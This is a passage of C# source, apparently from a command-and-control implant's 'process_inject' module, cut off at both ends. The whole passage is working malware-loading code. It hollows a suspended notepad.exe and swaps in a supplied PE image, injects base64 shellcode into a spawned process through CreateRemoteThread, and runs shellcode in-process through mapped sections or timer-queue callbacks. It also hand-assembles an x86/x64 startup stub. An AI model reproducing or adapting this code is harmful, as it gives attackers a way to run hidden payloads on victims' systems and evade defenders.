            if (!ReadProcessMemory(hProcess, new IntPtr(pbi.PebBaseAddress.ToInt64() + ibOff), b, b.Length, out nr)) return IntPtr.Zero;
            return IntPtr.Size == 8 ? new IntPtr(BitConverter.ToInt64(b, 0)) : new IntPtr(BitConverter.ToInt32(b, 0));
        }

        private static void ResolveImports(IntPtr hProcess, ulong remoteBase, byte[] data, PeInfo pe)
        {
            if (pe.ImportRva == 0 || pe.ImportSize == 0) return;
            int impOff = RvaToFileOffset(data, pe, pe.ImportRva);
            if (impOff < 0) return;
            int ptrSize = IntPtr.Size;
            IntPtr k32 = LoadLibraryA("kernel32.dll");
            IntPtr loadLib = k32 != IntPtr.Zero ? GetProcAddress(k32, "LoadLibraryA") : IntPtr.Zero;
            for (int off = impOff; off + 20 <= data.Length; off += 20)
            {
                uint nameRva = U32(data, off + 12);
                if (nameRva == 0) break;
                uint origThunk = U32(data, off);
                uint firstThunk = U32(data, off + 16);
                uint thunkRva = origThunk != 0 ? origThunk : firstThunk;
                int nameOff = RvaToFileOffset(data, pe, nameRva);
                if (nameOff < 0) continue;
                string dllName = ReadCString(data, nameOff);
                if (string.IsNullOrEmpty(dllName)) continue;
                if (loadLib != IntPtr.Zero)
                {
                    byte[] nb = Encoding.ASCII.GetBytes(dllName + "\0");
                    IntPtr remoteStr = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)nb.Length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                    if (remoteStr != IntPtr.Zero)
                    {
                        IntPtr bw;
                        WriteProcessMemory(hProcess, remoteStr, nb, nb.Length, out bw);
                        uint tid;
                        IntPtr th = CreateRemoteThread(hProcess, IntPtr.Zero, UIntPtr.Zero, loadLib, remoteStr, 0, out tid);
                        if (th != IntPtr.Zero) { WaitForSingleObject(th, 5000); CloseHandle(th); }
                        VirtualFreeEx(hProcess, remoteStr, 0, 0x8000);
                    }
                }
                IntPtr hmod = LoadLibraryA(dllName);
                if (hmod == IntPtr.Zero) continue;
                int thunkOff = RvaToFileOffset(data, pe, thunkRva);
                if (thunkOff < 0) continue;
                for (int idx = 0; ; idx++)
                {
                    int at = thunkOff + idx * ptrSize;
                    if (at + ptrSize > data.Length) break;
                    ulong val = ptrSize == 8 ? U64(data, at) : U32(data, at);
                    if (val == 0) break;
                    IntPtr fn = IntPtr.Zero;
                    bool isOrdinal = ptrSize == 8 ? (val & 0x8000000000000000UL) != 0 : (val & 0x80000000UL) != 0;
                    if (isOrdinal)
                    {
                        fn = GetProcAddressOrdinal(hmod, new IntPtr((int)(val & 0xFFFF)));
                    }
                    else
                    {
                        int hintOff = RvaToFileOffset(data, pe, (uint)(val & 0x7FFFFFFFUL));
                        if (hintOff >= 0 && hintOff + 2 < data.Length)
                        {
                            string fnName = ReadCString(data, hintOff + 2);
                            if (!string.IsNullOrEmpty(fnName)) fn = GetProcAddress(hmod, fnName);
                        }
                    }
                    if (fn != IntPtr.Zero)
                    {
                        byte[] pb = PtrBytes(fn);
                        IntPtr bw;
                        WriteProcessMemory(hProcess, new IntPtr((long)remoteBase + (long)firstThunk + idx * ptrSize), pb, pb.Length, out bw);
                    }
                }
            }
        }

        private static string WriteProcessParams(IntPtr hProcess, string imagePath, string cmdline, IntPtr remoteStdWrite)
        {
            IntPtr imgUs = IntPtr.Zero, cmdUs = IntPtr.Zero, dirUs = IntPtr.Zero, dllUs = IntPtr.Zero, paramsPtr = IntPtr.Zero;
            IntPtr imgBuf = IntPtr.Zero, cmdBuf = IntPtr.Zero, dirBuf = IntPtr.Zero, dllBuf = IntPtr.Zero;
            IntPtr envBlock = IntPtr.Zero;
            try
            {
                string dir = "";
                try { dir = Path.GetDirectoryName(imagePath); } catch (Exception) { }
                if (string.IsNullOrEmpty(dir)) dir = @"C:\Windows\System32";
                string root = Environment.GetEnvironmentVariable("SystemRoot");
                if (string.IsNullOrEmpty(root)) root = @"C:\Windows";
                string dllPath = root + @"\System32;" + root + @";.";
                imgBuf = AllocUnicode(imagePath, out imgUs);
                cmdBuf = AllocUnicode(cmdline, out cmdUs);
                dirBuf = AllocUnicode(dir, out dirUs);
                dllBuf = AllocUnicode(dllPath, out dllUs);
                envBlock = GetEnvironmentStringsW();
                int st = RtlCreateProcessParametersEx(out paramsPtr, imgUs, dllUs, dirUs, cmdUs, envBlock, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 1);
                if (st != 0 || paramsPtr == IntPtr.Zero)
                    return "RtlCreateProcessParametersEx failed: 0x" + st.ToString("x");
                int maxLen = Marshal.ReadInt32(paramsPtr, 0);
                int len = Marshal.ReadInt32(paramsPtr, 4);
                int copyLen = len > 0 ? len : maxLen;
                if (copyLen < 256 || copyLen > 0x100000)
                    return "unexpected process parameters length: len=0x" + len.ToString("x") + ", max=0x" + maxLen.ToString("x");
                int allocNeed = Math.Max(copyLen, maxLen);
                byte[] buf = new byte[copyLen];
                Marshal.Copy(paramsPtr, buf, 0, copyLen);
                ulong localBase = (ulong)paramsPtr.ToInt64();
                int remoteSize = (allocNeed + 0xFFF) & ~0xFFF;
                IntPtr remoteParams = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)remoteSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                if (remoteParams == IntPtr.Zero) return "VirtualAllocEx(process parameters) failed errcode:" + Marshal.GetLastWin32Error();
                long delta = remoteParams.ToInt64() - paramsPtr.ToInt64();

                // std handles + STARTF_USESTDHANDLES in RTL_USER_PROCESS_PARAMETERS
                if (remoteStdWrite != IntPtr.Zero)
                {
                    int si = IntPtr.Size == 8 ? 0x20 : 0x18;
                    int so = IntPtr.Size == 8 ? 0x28 : 0x1C;
                    int se = IntPtr.Size == 8 ? 0x30 : 0x20;
                    int wf = IntPtr.Size == 8 ? 0xA4 : 0x68;
                    WritePtr(buf, si, IntPtr.Zero);
                    WritePtr(buf, so, remoteStdWrite);
                    WritePtr(buf, se, remoteStdWrite);
                    if (wf + 4 <= buf.Length)
                    {
                        int f = BitConverter.ToInt32(buf, wf);
                        Buffer.BlockCopy(BitConverter.GetBytes(f | 0x100), 0, buf, wf, 4);
                    }
                }
                // relocate embedded pointers inside the parameters block (UNICODE_STRING buffers etc.)
                int[] ptrOffsets;
                if (IntPtr.Size == 8)
                    ptrOffsets = new int[] { 0x40, 0x58, 0x68, 0x78, 0xB8, 0xC8, 0xD8, 0xE8 };
                else
                    ptrOffsets = new int[] { 0x28, 0x34, 0x3C, 0x44, 0x74, 0x7C, 0x84, 0x8C };
                for (int i = 0; i < ptrOffsets.Length; i++)
                {
                    ulong v = (ulong)ReadPtr(buf, ptrOffsets[i]);
                    if (v >= localBase && v < localBase + (ulong)copyLen)
                        WritePtr(buf, ptrOffsets[i], new IntPtr((long)(v + (ulong)delta)));
                }
                // Environment block (if the pointer references an external block, copy it to target)
                int envOff = IntPtr.Size == 8 ? 0x80 : 0x48;
                long envVal = ReadPtr(buf, envOff);
                if (envVal != 0)
                {
                    ulong uev = (ulong)envVal;
                    if (uev >= localBase && uev < localBase + (ulong)copyLen)
                    {
                        WritePtr(buf, envOff, new IntPtr((long)(uev + (ulong)delta)));
                    }
                    else
                    {
                        int envBytes = 0;
                        try
                        {
                            IntPtr ep = new IntPtr(envVal);
                            while (envBytes < 0x200000)
                            {
                                ushort ch = (ushort)Marshal.ReadInt16(ep, envBytes);
                                envBytes += 2;
                                if (ch == 0)
                                {
                                    ushort ch2 = (ushort)Marshal.ReadInt16(ep, envBytes);
                                    envBytes += 2;
                                    if (ch2 == 0) break;
                                    envBytes -= 2;
                                }
                            }
                        }
                        catch (Exception) { envBytes = 0; }
                        if (envBytes > 0)
                        {
                            byte[] eb = new byte[envBytes];
                            Marshal.Copy(new IntPtr(envVal), eb, 0, envBytes);
                            IntPtr remoteEnv = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)envBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                            if (remoteEnv != IntPtr.Zero)
                            {
                                IntPtr bw;
                                WriteProcessMemory(hProcess, remoteEnv, eb, eb.Length, out bw);
                                WritePtr(buf, envOff, remoteEnv);
                            }
                        }
                        else WritePtr(buf, envOff, IntPtr.Zero);
                    }
                }
                IntPtr written;
                if (!WriteProcessMemory(hProcess, remoteParams, buf, buf.Length, out written) || written.ToInt64() != buf.Length)
                    return "write process parameters failed errcode:" + Marshal.GetLastWin32Error();

                // patch PEB->ProcessParameters
                PROCESS_BASIC_INFORMATION pbi = GetPbi(hProcess);
                if (pbi.PebBaseAddress == IntPtr.Zero) return "NtQueryInformationProcess failed";
                int ppOff = IntPtr.Size == 8 ? 0x20 : 0x10;
                byte[] ppBytes = PtrBytes(remoteParams);
                if (!WriteProcessMemory(hProcess, new IntPtr(pbi.PebBaseAddress.ToInt64() + ppOff), ppBytes, ppBytes.Length, out written))
                    return "write PEB.ProcessParameters failed errcode:" + Marshal.GetLastWin32Error();
                return "";
            }
            finally
            {
                try { if (paramsPtr != IntPtr.Zero) RtlDestroyProcessParameters(paramsPtr); } catch (Exception) { }
                if (envBlock != IntPtr.Zero) try { FreeEnvironmentStringsW(envBlock); } catch (Exception) { }
                if (imgBuf != IntPtr.Zero) Marshal.FreeHGlobal(imgBuf);
                if (cmdBuf != IntPtr.Zero) Marshal.FreeHGlobal(cmdBuf);
                if (dirBuf != IntPtr.Zero) Marshal.FreeHGlobal(dirBuf);
                if (dllBuf != IntPtr.Zero) Marshal.FreeHGlobal(dllBuf);
            }
        }

        private static IntPtr BuildRemoteStartupStub(IntPtr hProcess, IntPtr remoteStdoutHandle, IntPtr entryPoint)
        {
            IntPtr k32 = LoadLibraryA("kernel32.dll");
            if (k32 == IntPtr.Zero) return IntPtr.Zero;
            IntPtr setStd = GetProcAddress(k32, "SetStdHandle");
            if (setStd == IntPtr.Zero) return IntPtr.Zero;
            IntPtr ntdll = LoadLibraryA("ntdll.dll");
            IntPtr rtlStart = ntdll != IntPtr.Zero ? GetProcAddress(ntdll, "RtlUserThreadStart") : IntPtr.Zero;
            List<byte> code = new List<byte>();
            if (IntPtr.Size == 8)
            {
                // sub rsp, 0x28
                code.AddRange(new byte[] { 0x48, 0x83, 0xEC, 0x28 });
                // mov rcx, -11 ; mov rdx, handle ; mov rax, SetStdHandle ; call rax
                code.Add(0xB9); code.AddRange(BitConverter.GetBytes(4294967285u));
                code.Add(0x48); code.Add(0xBA); code.AddRange(BitConverter.GetBytes(remoteStdoutHandle.ToInt64()));
                code.Add(0x48); code.Add(0xB8); code.AddRange(BitConverter.GetBytes(setStd.ToInt64()));
                code.AddRange(new byte[] { 0xFF, 0xD0 });
                // mov rcx, -12 ; mov rdx, handle ; mov rax, SetStdHandle ; call rax
                code.Add(0xB9); code.AddRange(BitConverter.GetBytes(4294967284u));
                code.Add(0x48); code.Add(0xBA); code.AddRange(BitConverter.GetBytes(remoteStdoutHandle.ToInt64()));
                code.Add(0x48); code.Add(0xB8); code.AddRange(BitConverter.GetBytes(setStd.ToInt64()));
                code.AddRange(new byte[] { 0xFF, 0xD0 });
                if (rtlStart != IntPtr.Zero)
                {
                    // mov rcx, entry ; xor edx, edx ; mov rax, RtlUserThreadStart ; call rax ; add rsp,0x28 ; ret
                    code.Add(0x48); code.Add(0xB9); code.AddRange(BitConverter.GetBytes(entryPoint.ToInt64()));
                    code.AddRange(new byte[] { 0x31, 0xD2 });
                    code.Add(0x48); code.Add(0xB8); code.AddRange(BitConverter.GetBytes(rtlStart.ToInt64()));
                    code.AddRange(new byte[] { 0xFF, 0xD0 });
                    code.AddRange(new byte[] { 0x48, 0x83, 0xC4, 0x28, 0xC3 });
                }
                else
                {
                    code.Add(0x48); code.Add(0xB8); code.AddRange(BitConverter.GetBytes(entryPoint.ToInt64()));
                    code.AddRange(new byte[] { 0x48, 0x83, 0xC4, 0x28, 0xFF, 0xE0 });
                }
            }
            else
            {
                // push handle ; push -11 ; mov eax, SetStdHandle ; call eax
                code.Add(0x68); code.AddRange(BitConverter.GetBytes(remoteStdoutHandle.ToInt32()));
                code.AddRange(new byte[] { 0x6A, 0xF5 });
                code.Add(0xB8); code.AddRange(BitConverter.GetBytes(setStd.ToInt32()));
                code.AddRange(new byte[] { 0xFF, 0xD0 });
                code.Add(0x68); code.AddRange(BitConverter.GetBytes(remoteStdoutHandle.ToInt32()));
                code.AddRange(new byte[] { 0x6A, 0xF4 });
                code.Add(0xB8); code.AddRange(BitConverter.GetBytes(setStd.ToInt32()));
                code.AddRange(new byte[] { 0xFF, 0xD0 });
                if (rtlStart != IntPtr.Zero)
                {
                    code.Add(0x6A); code.Add(0x00);
                    code.Add(0x68); code.AddRange(BitConverter.GetBytes(entryPoint.ToInt32()));
                    code.Add(0xB8); code.AddRange(BitConverter.GetBytes(rtlStart.ToInt32()));
                    code.AddRange(new byte[] { 0xFF, 0xD0, 0xC3 });
                }
                else
                {
                    code.Add(0xB8); code.AddRange(BitConverter.GetBytes(entryPoint.ToInt32()));
                    code.AddRange(new byte[] { 0xFF, 0xE0 });
                }
            }
            byte[] stub = code.ToArray();
            IntPtr mem = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)stub.Length, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (mem == IntPtr.Zero) return IntPtr.Zero;
            IntPtr bw;
            if (!WriteProcessMemory(hProcess, mem, stub, stub.Length, out bw)) return IntPtr.Zero;
            return mem;
        }

        private static IntPtr AllocUnicode(string text, out IntPtr usPtr)
        {
            string s = text ?? "";
            byte[] raw = Encoding.Unicode.GetBytes(s);
            IntPtr buf = Marshal.AllocHGlobal(raw.Length + 2);
            Marshal.Copy(raw, 0, buf, raw.Length);
            Marshal.WriteInt16(buf, raw.Length, 0);
            usPtr = Marshal.AllocHGlobal(IntPtr.Size == 8 ? 16 : 8);
            if (IntPtr.Size == 8)
            {
                Marshal.WriteInt16(usPtr, 0, (short)raw.Length);
                Marshal.WriteInt16(usPtr, 2, (short)(raw.Length + 2));
                Marshal.WriteIntPtr(usPtr, 8, buf);
            }
            else
            {
                Marshal.WriteInt16(usPtr, 0, (short)raw.Length);
                Marshal.WriteInt16(usPtr, 2, (short)(raw.Length + 2));
                Marshal.WriteIntPtr(usPtr, 4, buf);
            }
            return buf;
        }

        private static void WritePtr(byte[] buf, int off, IntPtr val)
        {
            if (IntPtr.Size == 8) Buffer.BlockCopy(BitConverter.GetBytes(val.ToInt64()), 0, buf, off, 8);
            else Buffer.BlockCopy(BitConverter.GetBytes(val.ToInt32()), 0, buf, off, 4);
        }

        private static long ReadPtr(byte[] buf, int off)
        {
            if (IntPtr.Size == 8) return BitConverter.ToInt64(buf, off);
            return BitConverter.ToInt32(buf, off);
        }

        private static byte[] PtrBytes(IntPtr p)
        {
            return IntPtr.Size == 8 ? BitConverter.GetBytes(p.ToInt64()) : BitConverter.GetBytes(p.ToInt32());
        }

        private static PROCESS_BASIC_INFORMATION GetPbi(IntPtr hProcess)
        {
            PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
            int rl;
            int size = Marshal.SizeOf(typeof(PROCESS_BASIC_INFORMATION));
            IntPtr p = Marshal.AllocHGlobal(size);
            try
            {
                int st = NtQueryInformationProcess(hProcess, 0, p, size, out rl);
                if (st != 0) return pbi;
                pbi = (PROCESS_BASIC_INFORMATION)Marshal.PtrToStructure(p, typeof(PROCESS_BASIC_INFORMATION));
                return pbi;
            }
            finally { Marshal.FreeHGlobal(p); }
        }

        // ================= Process Hollowing =================
        private static object Hollow(IDictionary<string, object> args, Dictionary<string, object> o)
        {
            string mode = "hollow";
            byte[] data = ReadPe(args);
            if (data == null || data.Length == 0) return Fail(o, mode, "PROCESS_INJECT_NO_DATA", "data (base64) is required");
            PeInfo pe = ParsePe(data);
            string hostPath = Str(args, new string[] { "fakePath", "imagePath", "host", "excuteFile" }, @"C:\Windows\System32\notepad.exe");
            string startupArgs = Str(args, new string[] { "startupArgs", "args", "arguments", "commandLine" }, "");
            bool wait = Flag(args, new string[] { "wait" }, true);
            bool capture = Flag(args, new string[] { "captureOutput", "capture" }, true);
            int timeoutMs = (int)Util.LongArg(args, new string[] { "timeout", "timeoutMs", "readWaitTime", "waitMs" }, 120000);
            if (timeoutMs <= 0) timeoutMs = 120000;
            if (timeoutMs > 600000) timeoutMs = 600000;

            IntPtr hRead = IntPtr.Zero, hWrite = IntPtr.Zero;
            Win32.PROCESS_INFORMATION pi = new Win32.PROCESS_INFORMATION();
            Thread pump = null; MemoryStream ms = null;
            try
            {
                string cmdline = Quote(hostPath) + (startupArgs.Length > 0 ? " " + startupArgs : "");
                Win32.STARTUPINFO si = new Win32.STARTUPINFO();
                si.cb = Marshal.SizeOf(typeof(Win32.STARTUPINFO));
                if (capture)
                {
                    if (Win32.CreateInheritablePipe(out hRead, out hWrite))
                    {
                        si.dwFlags = (int)STARTF_USESTDHANDLES;
                        si.hStdOutput = hWrite;
                        si.hStdError = hWrite;
                    }
                    else capture = false;
                }
                string cerr;
                if (!TokenCtx.CreateProcess(new StringBuilder(cmdline), capture, CREATE_SUSPENDED | CREATE_NO_WINDOW, ref si, null, out pi, out cerr))
                {
                    if (hWrite != IntPtr.Zero) { CloseQuiet(hWrite); hWrite = IntPtr.Zero; }
                    return Fail(o, mode, "PROCESS_INJECT_SPAWN", "CreateProcessW failed: " + cerr);
                }
                if (hWrite != IntPtr.Zero) { CloseQuiet(hWrite); hWrite = IntPtr.Zero; }

                // read PEB image base
                PROCESS_BASIC_INFORMATION pbi = GetPbi(pi.hProcess);
                if (pbi.PebBaseAddress == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_PEB", "NtQueryInformationProcess failed");
                int ibOff = IntPtr.Size == 8 ? 0x10 : 0x08;
                byte[] oldBaseBytes = new byte[IntPtr.Size];
                IntPtr nread;
                if (!ReadProcessMemory(pi.hProcess, new IntPtr(pbi.PebBaseAddress.ToInt64() + ibOff), oldBaseBytes, oldBaseBytes.Length, out nread))
                    return Fail(o, mode, "PROCESS_INJECT_PEB", "ReadProcessMemory(PEB.ImageBase) failed errcode:" + Marshal.GetLastWin32Error());
                IntPtr oldBase = IntPtr.Size == 8 ? new IntPtr(BitConverter.ToInt64(oldBaseBytes, 0)) : new IntPtr(BitConverter.ToInt32(oldBaseBytes, 0));

                // unmap host image
                NtUnmapViewOfSection(pi.hProcess, oldBase);

                // allocate image at preferred base, fallback arbitrary + relocations
                IntPtr remoteBase = VirtualAllocEx(pi.hProcess, new IntPtr((long)pe.ImageBase), pe.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (remoteBase == IntPtr.Zero)
                {
                    remoteBase = VirtualAllocEx(pi.hProcess, IntPtr.Zero, pe.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                    if (remoteBase == IntPtr.Zero)
                        return Fail(o, mode, "PROCESS_INJECT_ALLOC", "VirtualAllocEx failed errcode:" + Marshal.GetLastWin32Error());
                }
                byte[] image = BuildImage(data, pe, (ulong)remoteBase.ToInt64());
                IntPtr written;
                if (!WriteProcessMemory(pi.hProcess, remoteBase, image, image.Length, out written) || written.ToInt64() != image.Length)
                    return Fail(o, mode, "PROCESS_INJECT_WRITE", "WriteProcessMemory failed errcode:" + Marshal.GetLastWin32Error());

                // resolve imports against the hollowed image
                ResolveImports(pi.hProcess, (ulong)remoteBase.ToInt64(), data, pe);

                // update PEB image base
                byte[] newBaseBytes = PtrBytes(remoteBase);
                if (!WriteProcessMemory(pi.hProcess, new IntPtr(pbi.PebBaseAddress.ToInt64() + ibOff), newBaseBytes, newBaseBytes.Length, out written))
                    return Fail(o, mode, "PROCESS_INJECT_PEB", "WriteProcessMemory(PEB.ImageBase) failed errcode:" + Marshal.GetLastWin32Error());

                // redirect thread entry point
                IntPtr ctx = Marshal.AllocHGlobal(0x500);
                try
                {
                    for (int i = 0; i < 0x500; i++) Marshal.WriteByte(ctx, i, 0);
                    if (IntPtr.Size == 8)
                    {
                        Marshal.WriteInt32(ctx, 0x30, (int)(CONTEXT_AMD64 | CONTEXT_CONTROL | CONTEXT_INTEGER));
                        if (!GetThreadContext(pi.hThread, ctx)) return Fail(o, mode, "PROCESS_INJECT_CTX", "GetThreadContext failed errcode:" + Marshal.GetLastWin32Error());
                        Marshal.WriteInt64(ctx, 0xF8, (long)remoteBase + (long)pe.EntryRva);
                        if (!SetThreadContext(pi.hThread, ctx)) return Fail(o, mode, "PROCESS_INJECT_CTX", "SetThreadContext failed errcode:" + Marshal.GetLastWin32Error());
                    }
                    else
                    {
                        Marshal.WriteInt32(ctx, 0x00, (int)(CONTEXT_I386 | CONTEXT_CONTROL | CONTEXT_INTEGER));
                        if (!GetThreadContext(pi.hThread, ctx)) return Fail(o, mode, "PROCESS_INJECT_CTX", "GetThreadContext failed errcode:" + Marshal.GetLastWin32Error());
                        Marshal.WriteInt32(ctx, 0xB8, (int)((uint)remoteBase.ToInt32() + pe.EntryRva));
                        if (!SetThreadContext(pi.hThread, ctx)) return Fail(o, mode, "PROCESS_INJECT_CTX", "SetThreadContext failed errcode:" + Marshal.GetLastWin32Error());
                    }
                }
                finally { Marshal.FreeHGlobal(ctx); }

                if (ResumeThread(pi.hThread) == 0xFFFFFFFF)
                    return Fail(o, mode, "PROCESS_INJECT_RESUME", "ResumeThread failed errcode:" + Marshal.GetLastWin32Error());
                int pid = pi.dwProcessId;
                if (capture && hRead != IntPtr.Zero) DrainPipeAsync(hRead, out pump, out ms);
                bool timedOut; int exitCode;
                byte[] output = FinishProcess(pi.hProcess, pi.hThread, hRead, pump, ms, timeoutMs, wait, capture, out timedOut, out exitCode);
                string text = Util.DecodeAuto(output);
                o["success"] = true;
                o["module"] = "process_inject";
                o["mode"] = mode;
                o["operation"] = mode;
                o["pid"] = pid;
                o["peSize"] = data.Length;
                o["imageBase"] = "0x" + remoteBase.ToInt64().ToString("x");
                o["preferredBase"] = "0x" + pe.ImageBase.ToString("x");
                o["entryPoint"] = "0x" + (remoteBase.ToInt64() + pe.EntryRva).ToString("x");
                o["wait"] = wait;
                o["timedOut"] = timedOut;
                o["exitCode"] = exitCode;
                o["output"] = text;
                if (output != null) o["outputBase64"] = Convert.ToBase64String(output);
                return o;
            }
            finally
            {
                CloseQuiet(hRead);
                CloseQuiet(hWrite);
                CloseQuiet(pi.hThread);
                CloseQuiet(pi.hProcess);
            }
        }

        // ================= Shellcode Runner (spawn + inject) =================
        private static object ScRunner(IDictionary<string, object> args, Dictionary<string, object> o)
        {
            string mode = "scrunner";
            byte[] sc = ReadShellcode(args);
            if (sc == null || sc.Length == 0) return Fail(o, mode, "PROCESS_INJECT_NO_DATA", "data (base64) is required");
            string hostPath = Str(args, new string[] { "fakePath", "imagePath", "host", "excuteFile" }, @"C:\Windows\System32\notepad.exe");
            string startupArgs = Str(args, new string[] { "startupArgs", "args", "arguments", "commandLine" }, "");
            bool wait = Flag(args, new string[] { "wait" }, true);
            bool capture = Flag(args, new string[] { "captureOutput", "capture" }, true);
            int timeoutMs = (int)Util.LongArg(args, new string[] { "timeout", "timeoutMs", "readWaitTime", "waitMs" }, 120000);
            if (timeoutMs <= 0) timeoutMs = 120000;
            if (timeoutMs > 600000) timeoutMs = 600000;
            IntPtr hRead = IntPtr.Zero, hWrite = IntPtr.Zero;
            Win32.PROCESS_INFORMATION pi = new Win32.PROCESS_INFORMATION();
            Thread pump = null; MemoryStream ms = null;
            try
            {
                string cmdline = Quote(hostPath) + (startupArgs.Length > 0 ? " " + startupArgs : "");
                Win32.STARTUPINFO si = new Win32.STARTUPINFO();
                si.cb = Marshal.SizeOf(typeof(Win32.STARTUPINFO));
                if (capture)
                {
                    if (Win32.CreateInheritablePipe(out hRead, out hWrite))
                    {
                        si.dwFlags = (int)STARTF_USESTDHANDLES;
                        si.hStdOutput = hWrite;
                        si.hStdError = hWrite;
                    }
                    else capture = false;
                }
                string cerr;
                if (!TokenCtx.CreateProcess(new StringBuilder(cmdline), capture, CREATE_SUSPENDED | CREATE_NO_WINDOW, ref si, null, out pi, out cerr))
                {
                    if (hWrite != IntPtr.Zero) { CloseQuiet(hWrite); hWrite = IntPtr.Zero; }
                    return Fail(o, mode, "PROCESS_INJECT_SPAWN", "CreateProcessW failed: " + cerr);
                }
                if (hWrite != IntPtr.Zero) { CloseQuiet(hWrite); hWrite = IntPtr.Zero; }
                IntPtr remote = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)sc.Length, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (remote == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_ALLOC", "VirtualAllocEx failed errcode:" + Marshal.GetLastWin32Error());
                IntPtr written;
                if (!WriteProcessMemory(pi.hProcess, remote, sc, sc.Length, out written) || written.ToInt64() != sc.Length)
                    return Fail(o, mode, "PROCESS_INJECT_WRITE", "WriteProcessMemory failed errcode:" + Marshal.GetLastWin32Error());
                uint tid;
                IntPtr th = CreateRemoteThread(pi.hProcess, IntPtr.Zero, UIntPtr.Zero, remote, IntPtr.Zero, 0, out tid);
                if (th == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_THREAD", "CreateRemoteThread failed errcode:" + Marshal.GetLastWin32Error());
                CloseQuiet(th);
                ResumeThread(pi.hThread);
                int pid = pi.dwProcessId;
                if (capture && hRead != IntPtr.Zero) DrainPipeAsync(hRead, out pump, out ms);
                bool timedOut; int exitCode;
                byte[] output = FinishProcess(pi.hProcess, pi.hThread, hRead, pump, ms, timeoutMs, wait, capture, out timedOut, out exitCode);
                string text = Util.DecodeAuto(output);
                o["success"] = true;
                o["module"] = "process_inject";
                o["mode"] = mode;
                o["operation"] = mode;
                o["pid"] = pid;
                o["peSize"] = sc.Length;
                o["scSize"] = sc.Length;
                o["shellcodeSize"] = sc.Length;
                o["remoteBase"] = "0x" + remote.ToInt64().ToString("x");
                o["wait"] = wait;
                o["timedOut"] = timedOut;
                o["exitCode"] = exitCode;
                o["output"] = text;
                if (output != null) o["outputBase64"] = Convert.ToBase64String(output);
                return o;
            }
            finally
            {
                CloseQuiet(hRead);
                CloseQuiet(hWrite);
                CloseQuiet(pi.hThread);
                CloseQuiet(pi.hProcess);
            }
        }

        // ================= Inline shellcode =================
        private static object InlineSc(IDictionary<string, object> args, Dictionary<string, object> o)
        {
            string mode = "inline";
            byte[] sc = ReadShellcode(args);
            if (sc == null || sc.Length == 0) return Fail(o, mode, "PROCESS_INJECT_NO_DATA", "data (base64) is required");
            string method = Str(args, new string[] { "method", "execMethod", "execMode" }, "create_thread").Trim().ToLowerInvariant();
            int waitMs = (int)Util.LongArg(args, new string[] { "waitMs", "timeout", "timeoutMs" }, 0);
            if (waitMs < 0) waitMs = 0;
            if (waitMs > 120000) waitMs = 120000;
            IntPtr mem = IntPtr.Zero, hSection = IntPtr.Zero, hTimer = IntPtr.Zero, th = IntPtr.Zero;
            uint tid = 0;
            try
            {
                if (method == "section" || method == "memmap" || method == "mapped")
                {
                    int st;
                    IntPtr maxSizePtr = Marshal.AllocHGlobal(8);
                    try
                    {
                        Marshal.WriteInt64(maxSizePtr, 0, sc.Length);
                        st = NtCreateSection(out hSection, SECTION_ALL_ACCESS, IntPtr.Zero, maxSizePtr, PAGE_EXECUTE_READWRITE, SEC_COMMIT, IntPtr.Zero);
                    }
                    finally { Marshal.FreeHGlobal(maxSizePtr); }
                    if (st != 0) return Fail(o, mode, "PROCESS_INJECT_SECTION", "NtCreateSection failed: 0x" + st.ToString("x"));
                    IntPtr baseAddr = IntPtr.Zero;
                    IntPtr viewSize = new IntPtr(sc.Length);
                    st = NtMapViewOfSection(hSection, GetCurrentProcess(), ref baseAddr, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, ref viewSize, 1, 0, PAGE_EXECUTE_READWRITE);
                    if (st != 0) return Fail(o, mode, "PROCESS_INJECT_MAP", "NtMapViewOfSection failed: 0x" + st.ToString("x"));
                    Marshal.Copy(sc, 0, baseAddr, sc.Length);
                    FlushInstructionCache(GetCurrentProcess(), baseAddr, new UIntPtr((uint)sc.Length));
                    st = NtCreateThreadEx(out th, THREAD_ALL_ACCESS, IntPtr.Zero, GetCurrentProcess(), baseAddr, IntPtr.Zero, 0, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                    if (st != 0 || th == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_THREAD", "NtCreateThreadEx(section) failed: 0x" + st.ToString("x"));
                    if (waitMs > 0) WaitForSingleObject(th, (uint)waitMs);
                    o["method"] = "section";
                    o["baseAddress"] = "0x" + baseAddr.ToInt64().ToString("x");
                }
                else if (method == "callback" || method == "timerqueue" || method == "timer")
                {
                    mem = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)sc.Length), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                    if (mem == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_ALLOC", "VirtualAlloc failed errcode:" + Marshal.GetLastWin32Error());
                    Marshal.Copy(sc, 0, mem, sc.Length);
                    FlushInstructionCache(GetCurrentProcess(), mem, new UIntPtr((uint)sc.Length));
                    bool ok = CreateTimerQueueTimer(out hTimer, IntPtr.Zero, mem, IntPtr.Zero, 0, 0, 0x8);
                    if (!ok) return Fail(o, mode, "PROCESS_INJECT_TIMER", "CreateTimerQueueTimer failed errcode:" + Marshal.GetLastWin32Error());
                    if (waitMs > 0) Thread.Sleep(waitMs);
                    try { DeleteTimerQueueTimer(IntPtr.Zero, hTimer, IntPtr.Zero); } catch (Exception) { }
                    hTimer = IntPtr.Zero;
                    o["method"] = "callback";
                    o["baseAddress"] = "0x" + mem.ToInt64().ToString("x");
                }
                else
                {
